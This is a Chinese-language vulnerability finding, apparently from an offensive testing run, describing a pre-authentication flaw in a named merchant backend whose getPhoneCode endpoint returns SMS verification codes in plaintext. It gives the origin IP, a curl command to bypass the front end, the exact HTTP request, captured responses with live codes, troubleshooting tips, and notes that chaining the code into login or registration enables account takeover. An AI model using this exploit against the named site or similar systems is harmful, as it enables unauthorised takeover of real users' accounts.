# sanf 商户后台 getPhoneCode 短信验证码明文回显（pre-auth）

## 前置条件
- 无需任何会话/凭据（pre-auth）。
- 直连源站：`curl --resolve sanf.binlizf.com:443:156.238.123.175 -x 127.0.0.1:7890`（按需代理）。
- phone 参数需为形如 <PHONE> 的手机号格式；其余形态仅回 28B「手机号不正确」，不触发短信网关。

## 请求
```
POST /ht.php?c=Login&a=getPhoneCode HTTP/2
Host: sanf.binlizf.com
Content-Type: application/x-www-form-urlencoded

phone=<PHONE>&stype=1
```

## 判据
- HTTP 200，~192B JSON：短信网关完整返回被原样拼进响应，`0.content` 内含明文 6 位验证码与签名【pay】：

```json
{"code":"-1","msg":"短信发送失败-3","0":{"result":"-3","content":"尊敬的会员，您的验证码是306205。【pay】"}}
```

- `code:-1 / result:-3` 是网关/运营商侧拒发（下行受阻），但验证码生成无鉴权、每次请求均为新码（实测连发 4 次：306205/662000/962573/753472）。
- 一旦网关可用、或找到接受该 smscode 的消费端（如 registerAct/loginAct 的 smscode 字段），即可在无短信通道的情况下完成注册/登录接管。

## 失败常见原因
- phone 不符合目标接受的格式 → 只回「手机号不正确」（28B），不发码。
- 网关 result:-3 → 真实短信未下发，但响应里仍可能含新码（注意看 content）。
- 未 --resolve 到正确源站 / 走错出口 → 连不上或被 WAF 拦。

## 溯源
kali-artex VM，curl/python requests 经 127.0.0.1:7890 + --resolve 156.238.123.175，UTC 2026-11-13 14:18 前后多次复现（task#14 finding#593，verdict=verified / confirmed）。